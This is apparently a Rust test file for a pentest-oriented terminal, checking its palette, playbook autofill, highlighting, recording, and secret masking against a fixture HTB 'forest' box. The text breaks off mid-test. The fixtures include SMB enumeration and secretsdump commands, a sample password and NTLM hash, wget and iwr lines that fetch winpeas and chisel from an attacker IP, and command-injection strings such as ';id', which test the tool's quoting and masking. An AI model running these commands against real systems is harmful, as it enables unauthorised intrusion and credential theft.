use std::collections::HashMap;
use std::fs;
use std::path::PathBuf;

use chrono::Local;
use tempfile::TempDir;

use pwn_term::broker::model::{shell_single_quote, CredInfo, ScanStatus, ServeStatus, ServedFile};
use pwn_term::broker::paths::BrokerPaths;
use pwn_term::broker::playbooks::{build_auto_vars, fill_placeholders};
use pwn_term::broker::{read_snapshot, BrokerWatcher};
use pwn_term::config::{CustomHighlightRule, HighlightConfig, RecordConfig};
use pwn_term::highlight::rules::RuleKind;
use pwn_term::highlight::SemanticHighlighter;
use pwn_term::record::cast::CastWriter;
use pwn_term::record::casttext::{render_text_copy, write_text_copy};
use pwn_term::record::RecorderTap;
use pwn_term::terminal::backend::SessionBackend;
use pwn_term::terminal::layout::{SplitDir, Tab};
use pwn_term::terminal::Pane;
use pwn_term::theme::{Palette, Rgb, ThemeKind};
use pwn_term::ui::font::FontAtlas;
use pwn_term::ui::palette::{CommandPalette, PaletteAction, PaletteCategory, PlaceholderPrompt};
use pwn_term::ui::renderer::{render_frame, render_preedit, SearchState, Toast, ToastKind};

fn build_fixture() -> (TempDir, BrokerPaths) {
    let tmp = TempDir::new().unwrap();
    let opt = tmp.path().join("opt");
    let home = tmp.path().join("home");
    let box_dir = home.join("active").join("2026-12-17_htb_forest");
    let tgt_dir = box_dir.join("targets").join("dc01");

    fs::create_dir_all(opt.join("run").join("serve")).unwrap();
    fs::create_dir_all(opt.join("run").join("scans").join("box-forest-1")).unwrap();
    fs::create_dir_all(opt.join("run").join("recordings")).unwrap();
    fs::create_dir_all(opt.join("tools").join("playbooks").join("02-enum")).unwrap();
    fs::create_dir_all(opt.join("upload").join("chisel")).unwrap();
    fs::create_dir_all(tgt_dir.join("upload")).unwrap();
    fs::create_dir_all(tgt_dir.join("recordings")).unwrap();

    fs::write(tgt_dir.join("upload").join("winpeas.exe"), b"MZ").unwrap();
    fs::write(opt.join("upload").join("chisel").join("chisel.exe"), b"MZ").unwrap();

    let box_posix = box_dir.to_string_lossy().replace('\\', "/");
    fs::write(opt.join("run").join("box"), format!("{box_posix}\n")).unwrap();

    fs::write(
        box_dir.join("box.toml"),
        r#"
schema = 1
id = "box-forest-1"
name = "forest"
platform = "htb"
os = "windows"
difficulty = "easy"
status = "active"
started = 2026-12-17T05:00:00Z
last_target = "dc01"
hosts = ["dc01"]
"#,
    )
    .unwrap();

    fs::write(
        tgt_dir.join("target.toml"),
        r#"
schema = 1
box_id = "box-forest-1"
box = "forest"
name = "dc01"
ips = ["10.10.10.161"]
hostnames = ["forest.htb.local", "dc01.forest.htb.local"]
scope = "external"
added = 2026-12-17T05:01:00Z
"#,
    )
    .unwrap();

    fs::write(
        box_dir.join("creds.toml"),
        r#"
schema = 1
box_id = "box-forest-1"

[[cred]]
n = 1
username = "svc-alfresco"
domain = "htb.local"
secret = "s3rvice"
kind = "password"
found_on = "dc01"
works_on = ["dc01"]
note = "AS-REP roast"

[[cred]]
n = 2
username = "Administrator"
domain = "htb.local"
secret = "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0"
kind = "ntlm"
found_on = "dc01"
works_on = ["dc01"]
note = "DCSync"
"#,
    )
    .unwrap();

    fs::write(
        opt.join("tools")
            .join("playbooks")
            .join("02-enum")
            .join("smb.md"),
        "\
{{{
Playbook: SMB Share Enumeration   02-enum/smb   2026.12.04
my
:s/<TargetIP>//g
'y

## List shares
```sh
nxc smb <TargetIP> -u '<User>' -p '<Pass>' --shares
smbclient //<TargetIP>/<ShareName> -U '<Domain>\\<User>%<Pass>'
```

END OF SMB PLAYBOOK
}}}
",
    )
    .unwrap();

    let paths = BrokerPaths {
        opt: opt.clone(),
        home: home.clone(),
        wsl_distro: None,
        opt_posix: opt.to_string_lossy().replace('\\', "/"),
        home_posix: home.to_string_lossy().replace('\\', "/"),
    };
    (tmp, paths)
}

#[test]
fn end_to_end_broker_palette_and_playbook_autofill() {
    let (_tmp, paths) = build_fixture();
    let mut snap = read_snapshot(&paths, None, false, 1);
    snap.vpn.running = true;
    snap.vpn.address = Some("10.10.14.23".into());

    assert_eq!(snap.active_box.as_ref().unwrap().name, "forest");
    assert_eq!(snap.creds.len(), 2);
    assert_eq!(snap.playbooks.len(), 1);

    // 1. Credentials in palette are masked by default and reveal on Tab
    let mut pal = CommandPalette::default();
    pal.open_with(
        PaletteCategory::Creds,
        &snap,
        snap.current_target(),
        false,
        true,
        4444,
    );
    assert!(!pal.items.is_empty());
    assert!(pal.items[0].preview.contains("••••"));
    pal.reveal_secrets = true;
    pal.rebuild(&snap, snap.current_target(), false, true, 4444);
    assert!(pal.items.iter().any(|i| i.preview.contains("s3rvice")));
    assert!(pal.items.iter().any(|i| i.preview.contains("-H")));

    // 2. Playbook auto-fill populates TargetIP/User/Pass/Domain and flags <ShareName>
    let pb = &snap.playbooks[0];
    let vars = build_auto_vars(&snap, snap.current_target(), snap.creds.first(), 4444, true);
    let masked_vars = build_auto_vars(
        &snap,
        snap.current_target(),
        snap.creds.first(),
        4444,
        false,
    );
    let (filled1, rem1) = fill_placeholders(&pb.commands[0].command, &vars);
    assert_eq!(
        filled1,
        "nxc smb 10.10.10.161 -u 'svc-alfresco' -p 's3rvice' --shares"
    );
    assert!(rem1.is_empty());

    let (filled2, rem2) = fill_placeholders(&pb.commands[1].command, &vars);
    let (masked2, _) = fill_placeholders(&pb.commands[1].command, &masked_vars);
    assert!(filled2.contains("10.10.10.161"));
    assert!(!masked2.contains("s3rvice"));
    assert_eq!(rem2, vec!["<ShareName>".to_string()]);
    let mut prompt = PlaceholderPrompt {
        raw_template: pb.commands[1].command.clone(),
        real_vars: vars,
        display_vars: masked_vars,
        pending: rem2,
        index: 0,
        values: std::collections::BTreeMap::new(),
        current_input: "SYSVOL".into(),
    };
    // Prompt preview must keep the secret masked while commit yields the real command.
    assert!(!prompt.preview().contains("s3rvice"));
    assert!(prompt.preview().contains("SYSVOL"));
    let final_cmd = prompt.commit_current().unwrap();
    assert_eq!(
        final_cmd,
        "smbclient //10.10.10.161/SYSVOL -U 'htb.local\\svc-alfresco%s3rvice'"
    );

    // 3. Target palette contains tag & IP insert actions
    pal.open_with(
        PaletteCategory::Targets,
        &snap,
        snap.current_target(),
        false,
        true,
        4444,
    );
    assert!(pal
        .items
        .iter()
        .any(|i| matches!(&i.action, PaletteAction::InsertText(t) if t == "10.10.10.161")));
}

#[test]
fn end_to_end_semantic_highlighting_with_custom_rule() {
    let (_tmp, paths) = build_fixture();
    let mut snap = read_snapshot(&paths, None, false, 1);
    snap.vpn.address = Some("10.10.14.23".into());
    // Use a synthetic Kali POSIX path in preview renders so local temp/user paths never appear.
    if let Some(b) = snap.active_box.as_mut() {
        b.folder_posix = "/home/kali/pwn-broker/active/2026-12-17_htb_forest".into();
    }

    let mut cfg = HighlightConfig::default();
    cfg.custom_rules.push(CustomHighlightRule {
        name: "spn".into(),
        pattern: r"MSSQLSvc/[^\s]+".into(),
        fg: "#FF9254".into(),
        bg: Some("#2B1910".into()),
        bold: true,
        underline: false,
        case_insensitive: true,
    });

    let mut hl = SemanticHighlighter::new(cfg, Some(&snap));
    let palette = Palette::cyclorama_dawn();

    let line = "[+] forest.htb.local (10.10.10.161) 88/tcp MAC 00:50:56:9a:bc:de MSSQLSvc/dc01:1433 from 10.10.14.23";
    let map: Vec<(usize, usize)> = line
        .char_indices()
        .enumerate()
        .map(|(col, (b, _))| (b, col))
        .collect();
    let spans = hl.scan_row(line, &map, &palette);

    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::BoxTarget && s.matched_text == "forest.htb.local"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::BoxTarget && s.matched_text == "10.10.10.161"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::PortProto && s.matched_text == "88/tcp"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::MacAddress && s.matched_text == "00:50:56:9a:bc:de"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::Custom && s.matched_text == "MSSQLSvc/dc01:1433"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::VpnIp && s.matched_text == "10.10.14.23"));
}

#[test]
fn end_to_end_recorder_writes_into_pwn_broker_target_folder() {
    let (_tmp, paths) = build_fixture();
    let snap = read_snapshot(&paths, None, false, 1);

    let tap = RecorderTap::new();
    let cfg = RecordConfig {
        auto_render_text: true,
        write_broker_marker: false,
        fallback_dir: None,
    };

    let (target, cast_path) = tap
        .start(1, Some("dc01"), 100, 30, None, &snap, &paths, &cfg, None)
        .unwrap();
    assert_eq!(target, "dc01");
    assert!(cast_path.starts_with(
        snap.active_box
            .as_ref()
            .unwrap()
            .folder_host
            .join("targets")
            .join("dc01")
            .join("recordings")
    ));

    tap.on_output(b"$ id\r\nuid=0(root) gid=0(root)\r\n");
    tap.on_resize(120, 40);
    tap.on_output(b"HTB{demo_flag_1234}\r\n");

    let finished = tap.stop().unwrap();
    assert!(finished.cast_path.is_file());
    let txt_path = finished.text_path.expect("expected auto-rendered .txt");
    let txt = fs::read_to_string(&txt_path).unwrap();
    assert!(txt.contains("box      forest  box-forest-1"));
    assert!(txt.contains("target   dc01"));
    assert!(txt.contains("uid=0(root) gid=0(root)"));
    assert!(txt.contains("HTB{demo_flag_1234}"));

    // Re-rendering via casttext CLI helper also succeeds cleanly.
    let re = write_text_copy(&finished.cast_path, "forest", "box-forest-1", "dc01").unwrap();
    assert_eq!(re, txt_path);

    // Verify CastWriter direct path doesn't clobber existing recording.
    let mut w = CastWriter::create(
        PathBuf::from(&finished.cast_path).with_file_name("extra.cast"),
        80,
        24,
        "forest dc01 box-forest-1",
        Local::now(),
    )
    .unwrap();
    w.write_output(b"ok\r\n").unwrap();
    w.finish().unwrap();
}

#[test]
fn headless_framebuffer_renders_cyclorama_dawn_hud_and_palette() {
    let (_tmp, paths) = build_fixture();
    let mut snap = read_snapshot(&paths, None, false, 1);
    snap.vpn.address = Some("10.10.14.23".into());
    // Use a synthetic Kali POSIX path in preview renders so local temp/user paths never appear.
    if let Some(b) = snap.active_box.as_mut() {
        b.folder_posix = "/home/kali/pwn-broker/active/2026-12-17_htb_forest".into();
    }

    let w = 1280u32;
    let h = 720u32;
    let mut buf = vec![0u32; (w * h) as usize];
    let palette = ThemeKind::CycloramaDawn.palette();
    let mut fonts = FontAtlas::new(None);
    let metrics = fonts.cell_metrics(14.5, 1.24);
    let mut hl = SemanticHighlighter::new(HighlightConfig::default(), Some(&snap));
    let mut modal = CommandPalette::default();
    modal.open_with(
        PaletteCategory::All,
        &snap,
        snap.current_target(),
        false,
        true,
        4444,
    );

    let toast = Toast {
        kind: ToastKind::Ok,
        message: "copied 10.10.10.161".into(),
        created: std::time::Instant::now(),
    };
    let panes = HashMap::new();
    let hit = render_frame(
        &mut buf,
        w,
        h,
        &palette,
        &mut fonts,
        metrics,
        &[],
        0,
        &panes,
        &snap,
        &mut hl,
        &modal,
        &SearchState::default(),
        Some(&toast),
        true,
        8,
        1.0,
    );

    assert!(hit.hl_toggle_btn.is_some());
    assert!(hit.theme_toggle_btn.is_some());
    // Ensure pixels were rendered across chrome, oklab horizon rule, modal, and HUD
    let non_black = buf
        .iter()
        .filter(|&&px| px != Rgb::from_hex(0x050507).to_u32())
        .count();
    assert!(
        non_black > 50_000,
        "expected full UI frame pixels, got {non_black}"
    );

    if let Ok(ppm_path) = std::env::var("PWN_TERM_PREVIEW_PPM") {
        let mut ppm = Vec::with_capacity((w * h * 3) as usize + 32);
        ppm.extend_from_slice(format!("P6\n{w} {h}\n255\n").as_bytes());
        for &px in &buf {
            ppm.push(((px >> 16) & 0xFF) as u8);
            ppm.push(((px >> 8) & 0xFF) as u8);
            ppm.push((px & 0xFF) as u8);
        }
        fs::write(ppm_path, ppm).unwrap();
    }
}

#[test]
fn headless_split_terminal_renders_pentest_semantic_highlights() {
    let (_tmp, paths) = build_fixture();
    let mut snap = read_snapshot(&paths, None, false, 1);
    snap.vpn.running = true;
    snap.vpn.interface = Some("tun0".into());
    snap.vpn.address = Some("10.10.14.23".into());
    snap.scans.push(ScanStatus {
        pid: 4242,
        box_id: "box-forest-1".into(),
        target: "dc01".into(),
        ip: "10.10.10.161".into(),
        plan: "full".into(),
    });
    snap.serve = Some(ServeStatus {
        pid: 4243,
        box_id: "box-forest-1".into(),
        box_name: "forest".into(),
        target: "dc01".into(),
        folder_posix: "/home/kali/pwn-broker/active/forest/targets/dc01/upload".into(),
        secret: "aB9kQ2".into(),
        address: "10.10.14.23".into(),
        port: 8000,
        base_url: "http://10.10.14.23:8000".into(),
        upload_url_template: "http://10.10.14.23:8000/aB9kQ2/<filename>".into(),
        offered: vec![
            ServedFile {
                url_path: "/winpeas.exe".into(),
                full_url: "http://10.10.14.23:8000/aB9kQ2/winpeas.exe".into(),
                filename: "winpeas.exe".into(),
                linux_cmd: "wget http://10.10.14.23:8000/aB9kQ2/winpeas.exe".into(),
                windows_cmd: "iwr http://10.10.14.23:8000/aB9kQ2/winpeas.exe -OutFile winpeas.exe"
                    .into(),
            },
            ServedFile {
                url_path: "/chisel/chisel.exe".into(),
                full_url: "http://10.10.14.23:8000/aB9kQ2/chisel/chisel.exe".into(),
                filename: "chisel.exe".into(),
                linux_cmd: "wget http://10.10.14.23:8000/aB9kQ2/chisel/chisel.exe".into(),
                windows_cmd:
                    "iwr http://10.10.14.23:8000/aB9kQ2/chisel/chisel.exe -OutFile chisel.exe"
                        .into(),
            },
        ],
    });

    let left_output = concat!(
        "kali@kali:~$ nmap -sC -sV 10.10.10.161\r\n",
        "Nmap scan report for forest.htb.local (10.10.10.161)\r\n",
        "MAC Address: 00:50:56:9A:BC:DE (VMware)\r\n",
        "PORT     STATE SERVICE       VERSION\r\n",
        "88/tcp   open  kerberos-sec  Microsoft Windows Kerberos\r\n",
        "389/tcp  open  ldap          Microsoft Windows AD LDAP\r\n",
        "445/tcp  open  microsoft-ds  Windows Server 2016 (signing:False)\r\n",
        "5985/tcp open  http          http://10.10.10.161:5985/wsman\r\n",
        "\r\n",
        "kali@kali:~$ nxc smb 10.10.10.161 -u svc-alfresco -p 's3rvice' --shares\r\n",
        "SMB  10.10.10.161  445  DC01  [-] htb.local\\guest STATUS_LOGON_FAILURE\r\n",
        "SMB  10.10.10.161  445  DC01  [+] htb.local\\svc-alfresco:s3rvice (Pwn3d!)\r\n",
        "SMB  10.10.10.161  445  DC01  SYSVOL    READ,WRITE   NTDS.dit  web.config\r\n",
        "\r\n",
        "kali@kali:~$ secretsdump.py htb.local/svc-alfresco@10.10.10.161\r\n",
        "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\r\n",
        "Attacker tunnel: 10.10.14.23/23  Gateway: 10.10.14.1  Ref: CVE-2024-3094\r\n",
        "Flag captured: HTB{cyclorama_dawn_pwn_term_demo}\r\n",
        "kali@kali:~$ "
    );

    let right_output = concat!(
        "forest/dc01 > status\r\n",
        "┌──────────┬──────────────────────────────────┐\r\n",
        "│ box      │ forest (htb · windows · easy)    │\r\n",
        "│ target   │ dc01 · 10.10.10.161              │\r\n",
        "│ host     │ forest.htb.local                 │\r\n",
        "│ vpn      │ tun0 10.10.14.23                 │\r\n",
        "│ creds    │ 2 saved (lists/ up to date)      │\r\n",
        "│ scan     │ dc01 full running                │\r\n",
        "│ serve    │ http://10.10.14.23:8000 (2)      │\r\n",
        "└──────────┴──────────────────────────────────┘\r\n",
        "\r\n",
        "forest/dc01 > "
    );

    let left = Pane::new_headless(
        1,
        SessionBackend::Wsl {
            distro: "kali-linux".into(),
            cd_posix: None,
        },
        Some("dc01".into()),
        66,
        34,
        left_output.as_bytes(),
    );
    let rec_cfg = RecordConfig {
        auto_render_text: false,
        write_broker_marker: false,
        fallback_dir: None,
    };
    let _ = left.start_recording(&snap, &paths, &rec_cfg, None);

    let right = Pane::new_headless(
        2,
        SessionBackend::Exec {
            argv: vec!["pwn-broker".into()],
            cwd: None,
        },
        Some("dc01".into()),
        56,
        34,
        right_output.as_bytes(),
    );

    let mut tab = Tab::new(1, 1);
    tab.root.split_pane(1, SplitDir::Horizontal, 2);
    tab.focused = 1;

    let mut panes = HashMap::new();
    panes.insert(1, left);
    panes.insert(2, right);

    let w = 1360u32;
    let h = 800u32;
    let mut buf = vec![0u32; (w * h) as usize];
    let palette = ThemeKind::CycloramaDawn.palette();
    let mut fonts = FontAtlas::new(None);
    let metrics = fonts.cell_metrics(14.0, 1.25);
    let mut hl = SemanticHighlighter::new(HighlightConfig::default(), Some(&snap));
    let modal = CommandPalette::default();

    let hit = render_frame(
        &mut buf,
        w,
        h,
        &palette,
        &mut fonts,
        metrics,
        &[tab],
        0,
        &panes,
        &snap,
        &mut hl,
        &modal,
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );

    assert_eq!(hit.panes.len(), 2);
    let all_left_spans: Vec<_> = hit.panes[0].row_highlights.iter().flatten().collect();
    assert!(
        all_left_spans.len() >= 18,
        "expected rich semantic spans on pentest output, got {}",
        all_left_spans.len()
    );
    // Verify soft-wrapped tokens across 68-col split are highlighted intact!
    assert!(
        all_left_spans
            .iter()
            .any(|s| s.kind == RuleKind::SecretHash && s.matched_text.len() == 65),
        "expected wrapped 65-char NTLM LM:NT pair to highlight intact across WRAPLINE"
    );
    assert!(
        all_left_spans
            .iter()
            .any(|s| s.kind == RuleKind::Fault && s.matched_text == "STATUS_LOGON_FAILURE"),
        "expected wrapped STATUS_LOGON_FAILURE to highlight intact"
    );
    assert!(
        all_left_spans
            .iter()
            .any(|s| s.kind == RuleKind::Win && s.matched_text == "Pwn3d!"),
        "expected wrapped Pwn3d! to highlight intact"
    );
    assert!(
        all_left_spans
            .iter()
            .any(|s| s.kind == RuleKind::Cve && s.matched_text == "CVE-2024-3094"),
        "expected wrapped CVE-2024-3094 to highlight intact"
    );

    if let Ok(ppm_path) = std::env::var("PWN_TERM_LIVE_PPM") {
        let mut ppm = Vec::with_capacity((w * h * 3) as usize + 32);
        ppm.extend_from_slice(format!("P6\n{w} {h}\n255\n").as_bytes());
        for &px in &buf {
            ppm.push(((px >> 16) & 0xFF) as u8);
            ppm.push(((px >> 8) & 0xFF) as u8);
            ppm.push((px & 0xFF) as u8);
        }
        fs::write(ppm_path, ppm).unwrap();
    }

    // Also verify LX 512 Alabaster Day light mode rendering
    let day_palette = ThemeKind::AlabasterDay.palette();
    let mut day_buf = vec![0u32; (w * h) as usize];
    let mut day_tab = Tab::new(1, 1);
    day_tab.root.split_pane(1, SplitDir::Horizontal, 2);
    day_tab.focused = 1;
    let _day_hit = render_frame(
        &mut day_buf,
        w,
        h,
        &day_palette,
        &mut fonts,
        metrics,
        &[day_tab],
        0,
        &panes,
        &snap,
        &mut hl,
        &modal,
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );
    if let Ok(ppm_path) = std::env::var("PWN_TERM_DAY_PPM") {
        let mut ppm = Vec::with_capacity((w * h * 3) as usize + 32);
        ppm.extend_from_slice(format!("P6\n{w} {h}\n255\n").as_bytes());
        for &px in &day_buf {
            ppm.push(((px >> 16) & 0xFF) as u8);
            ppm.push(((px >> 8) & 0xFF) as u8);
            ppm.push((px & 0xFF) as u8);
        }
        fs::write(ppm_path, ppm).unwrap();
    }
}

#[test]
fn security_quoting_masking_and_json_redaction() {
    // Shell quoting handles apostrophes and control chars cleanly.
    assert_eq!(shell_single_quote("O'Brien"), "'O'\"'\"'Brien'");
    assert!(!shell_single_quote("ok\n;id").contains('\n'));

    // Impacket spec quotes accounts with spaces/apostrophes and targets safely.
    let cred = CredInfo {
        n: 1,
        username: "O'Brien".into(),
        domain: "corp.local".into(),
        secret: "p'ss;id".into(),
        kind: "password".into(),
        found_on: "dc01".into(),
        works_on: vec![],
        note: String::new(),
    };
    let spec = cred.impacket_spec("10.10.10.161;id");
    assert!(spec.starts_with('\''));
    assert!(spec.contains("O'\"'\"'Brien"));
    assert!(spec.contains("10.10.10.161;id"));

    // Context-aware playbook substitution escapes single quotes inside single-quoted args.
    let mut vars = std::collections::BTreeMap::new();
    vars.insert("<Pass>".into(), "p'ss".into());
    vars.insert("<User>".into(), "a\"b$c".into());
    let (filled, rem) = fill_placeholders("nxc smb 10.10.10.161 -u \"<User>\" -p '<Pass>'", &vars);
    assert!(rem.is_empty());
    assert_eq!(
        filled,
        "nxc smb 10.10.10.161 -u \"a\\\"b\\$c\" -p 'p'\\''ss'"
    );

    // Masked playbook palette must not leak secret in title or preview when reveal_secrets=false.
    let (_tmp, paths) = build_fixture();
    let mut snap = read_snapshot(&paths, None, false, 1);
    snap.serve = Some(ServeStatus {
        pid: 99,
        box_id: "box-forest-1".into(),
        box_name: "forest".into(),
        target: "dc01".into(),
        folder_posix: "/tmp/upload".into(),
        secret: "TOPSECRET99".into(),
        address: "10.10.14.23".into(),
        port: 8000,
        base_url: "http://10.10.14.23:8000".into(),
        upload_url_template: "http://10.10.14.23:8000/TOPSECRET99/<filename>".into(),
        offered: vec![ServedFile {
            url_path: "/winpeas.exe".into(),
            full_url: "http://10.10.14.23:8000/TOPSECRET99/winpeas.exe".into(),
            filename: "winpeas.exe".into(),
            linux_cmd: "wget http://10.10.14.23:8000/TOPSECRET99/winpeas.exe".into(),
            windows_cmd: "iwr http://10.10.14.23:8000/TOPSECRET99/winpeas.exe -OutFile winpeas.exe"
                .into(),
        }],
    });

    let mut pal = CommandPalette::default();
    pal.open_with(
        PaletteCategory::Playbooks,
        &snap,
        snap.current_target(),
        false,
        true,
        4444,
    );
    pal.active_playbook = Some("02-enum/smb".into());
    pal.query.clear();
    pal.rebuild(&snap, snap.current_target(), false, true, 4444);
    assert!(!pal.items.is_empty());
    for item in &pal.items {
        assert!(
            !item.title.contains("s3rvice"),
            "leaked password in title: {}",
            item.title
        );
        assert!(
            !item.preview.contains("s3rvice"),
            "leaked password in preview: {}",
            item.preview
        );
    }

    // Serve palette must mask upload secret when reveal_secrets=false.
    pal.open_with(
        PaletteCategory::Serve,
        &snap,
        snap.current_target(),
        false,
        true,
        4444,
    );
    for item in &pal.items {
        assert!(!item.subtitle.contains("TOPSECRET99"));
        assert!(!item.preview.contains("TOPSECRET99"));
    }

    // JSON snapshot serialization must never emit credential or serve secrets.
    let json = serde_json::to_string(&snap).unwrap();
    assert!(!json.contains("s3rvice"));
    assert!(!json.contains("31d6cfe0d16ae931b73c59d7e0c089c0"));
    assert!(!json.contains("TOPSECRET99"));
}

#[test]
fn recording_rejects_traversal_and_never_overwrites_concurrent_casts() {
    let (_tmp, paths) = build_fixture();
    let snap = read_snapshot(&paths, None, false, 1);
    let cfg = RecordConfig {
        auto_render_text: false,
        write_broker_marker: false,
        fallback_dir: None,
    };

    let tap = RecorderTap::new();
    let err = tap
        .start(
            1,
            Some("../sibling"),
            80,
            24,
            None,
            &snap,
            &paths,
            &cfg,
            None,
        )
        .unwrap_err();
    assert!(err.contains("invalid") || err.contains("disallowed"));

    // Two concurrent recordings started within the same second must produce distinct cast files.
    let tap1 = RecorderTap::new();
    let tap2 = RecorderTap::new();
    let (_, path1) = tap1
        .start(1, Some("dc01"), 80, 24, None, &snap, &paths, &cfg, None)
        .unwrap();
    let (_, path2) = tap2
        .start(2, Some("dc01"), 80, 24, None, &snap, &paths, &cfg, None)
        .unwrap();
    assert_ne!(path1, path2);
    tap1.on_output(b"first-session\r\n");
    tap2.on_output(b"second-session\r\n");
    tap1.stop().unwrap();
    tap2.stop().unwrap();
    assert!(fs::read_to_string(&path1)
        .unwrap()
        .contains("first-session"));
    assert!(fs::read_to_string(&path2)
        .unwrap()
        .contains("second-session"));
}

#[test]
fn casttext_preserves_text_across_narrowing_resize_and_bounds_scroll() {
    let tmp = TempDir::new().unwrap();
    let cast = tmp.path().join("resize.cast");
    fs::write(
        &cast,
        concat!(
            "{\"version\":3,\"term\":{\"cols\":10,\"rows\":4},\"timestamp\":1776400000,\"title\":\"t\"}\n",
            "[0.01,\"o\",\"abcdefghij\"]\n",
            "[0.02,\"r\",\"5x4\"]\n",
            "[0.03,\"o\",\"\\u001b[9999999Sdone\\r\\n\"]\n",
        ),
    )
    .unwrap();
    let rendered = render_text_copy(&cast, "box", "id", "dc01").unwrap();
    assert!(
        rendered.contains("abcdefghij"),
        "expected full pre-resize line to survive narrowing resize, got:\n{rendered}"
    );
    assert!(rendered.contains("done"));
}

#[test]
fn broker_watcher_detects_in_place_target_ip_update() {
    let (_tmp, paths) = build_fixture();
    let watcher = BrokerWatcher::start(paths.clone(), 80, None, false, None, None);
    let snap1 = watcher.refresh_now();
    assert_eq!(snap1.current_target().unwrap().ips, vec!["10.10.10.161"]);

    // Update target IP in place without changing target count.
    let target_toml = paths
        .home
        .join("active")
        .join("2026-12-17_htb_forest")
        .join("targets")
        .join("dc01")
        .join("target.toml");
    let updated = fs::read_to_string(&target_toml)
        .unwrap()
        .replace("10.10.10.161", "10.10.10.199");
    fs::write(&target_toml, updated).unwrap();

    // Wait briefly for the watcher poll loop to pick up the change automatically.
    let mut saw_update = false;
    for _ in 0..20 {
        std::thread::sleep(std::time::Duration::from_millis(50));
        if watcher
            .snapshot()
            .current_target()
            .is_some_and(|t| t.ips == vec!["10.10.10.199"])
        {
            saw_update = true;
            break;
        }
    }
    assert!(
        saw_update,
        "BrokerWatcher failed to publish in-place IP update"
    );
}

#[test]
fn broker_watcher_rescans_playbooks_when_asked() {
    let (_tmp, paths) = build_fixture();
    let watcher = BrokerWatcher::start(paths.clone(), 10_000, None, false, None, None);
    let wait_for = |count: usize| {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while watcher.snapshot().playbooks.len() != count {
            assert!(
                std::time::Instant::now() < deadline,
                "still {} playbooks, expected {count}",
                watcher.snapshot().playbooks.len()
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
    };
    wait_for(1);

    // The regular poll is ten seconds away; opening the palette must not wait for it.
    let folder = paths.opt.join("tools").join("playbooks").join("02-enum");
    fs::write(
        folder.join("ldap.md"),
        "```sh\nldapsearch -H <TargetIP>\n```\n",
    )
    .unwrap();
    watcher.look_again();
    wait_for(2);
}

#[test]
fn renderer_preserves_combining_marks_and_highlights_ipv6_and_adjacent_ipv4() {
    // 1. Combining acute accent (`e` + U+0301) must render visibly distinct from bare `e`.
    let w = 240u32;
    let h = 120u32;
    let palette = ThemeKind::CycloramaDawn.palette();
    let mut fonts = FontAtlas::new(None);
    let metrics = fonts.cell_metrics(16.0, 1.25);
    let snap = pwn_term::broker::model::BrokerSnapshot::default();
    let mut hl = SemanticHighlighter::new(HighlightConfig::default(), None);
    let modal = CommandPalette::default();

    let render_text =
        |bytes: &[u8], fonts: &mut FontAtlas, hl: &mut SemanticHighlighter| -> Vec<u32> {
            let pane = Pane::new_headless(
                1,
                SessionBackend::Local {
                    shell: None,
                    cwd: None,
                },
                None,
                20,
                4,
                bytes,
            );
            let tab = Tab::new(1, 1);
            let mut panes = HashMap::new();
            panes.insert(1, pane);
            let mut buf = vec![0u32; (w * h) as usize];
            render_frame(
                &mut buf,
                w,
                h,
                &palette,
                fonts,
                metrics,
                &[tab],
                0,
                &panes,
                &snap,
                hl,
                &modal,
                &SearchState::default(),
                None,
                false,
                4,
                1.0,
            );
            buf
        };

    let plain_buf = render_text(b"cafe\r\n", &mut fonts, &mut hl);
    let accent_buf = render_text("cafe\u{0301}\r\n".as_bytes(), &mut fonts, &mut hl);
    assert_ne!(
        plain_buf, accent_buf,
        "combining acute accent must render visibly distinct pixels"
    );

    // 2. Adjacent IPv4s, compressed IPv6, and bracketed IPv6 URLs all highlight accurately.
    let line = "10.10.10.1 10.10.10.2 ::1 2001:db8::1 http://[2001:db8::1]:8080/wsman";
    let map: Vec<(usize, usize)> = line
        .char_indices()
        .enumerate()
        .map(|(col, (b, _))| (b, col))
        .collect();
    let spans = hl.scan_row(line, &map, &palette);
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::IpAddress && s.matched_text == "10.10.10.1"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::IpAddress && s.matched_text == "10.10.10.2"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::IpAddress && s.matched_text == "::1"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::IpAddress && s.matched_text == "2001:db8::1"));
    assert!(spans
        .iter()
        .any(|s| s.kind == RuleKind::Url && s.matched_text == "http://[2001:db8::1]:8080/wsman"));

    // 3. `12:34:56` timestamp must NOT be flagged as IPv6, and `uid=0(root)` must match Win.
    let line2 = "12:34:56 uid=0(root) gid=0(root)";
    let map2: Vec<(usize, usize)> = line2
        .char_indices()
        .enumerate()
        .map(|(col, (b, _))| (b, col))
        .collect();
    let spans2 = hl.scan_row(line2, &map2, &palette);
    assert!(!spans2.iter().any(|s| s.kind == RuleKind::IpAddress));
    assert!(spans2
        .iter()
        .any(|s| s.kind == RuleKind::Win && s.matched_text == "uid=0(root)"));

    // 4. Target IP inside a URL must highlight as a full copyable URL (not discarded by BoxTarget).
    let (_tmp, paths) = build_fixture();
    let snap2 = read_snapshot(&paths, None, false, 1);
    let mut hl2 = SemanticHighlighter::new(HighlightConfig::default(), Some(&snap2));
    let url_line = "5985/tcp open http http://10.10.10.161:5985/wsman";
    let url_map: Vec<(usize, usize)> = url_line
        .char_indices()
        .enumerate()
        .map(|(col, (b, _))| (b, col))
        .collect();
    let url_spans = hl2.scan_row(url_line, &url_map, &palette);
    assert!(url_spans
        .iter()
        .any(|s| s.kind == RuleKind::Url && s.matched_text == "http://10.10.10.161:5985/wsman"));

    // 5. Cache must respect distinct `col_by_byte` column mappings for identical row text.
    let shifted_text = "10.10.10.99";
    let map_a: Vec<(usize, usize)> = shifted_text
        .char_indices()
        .enumerate()
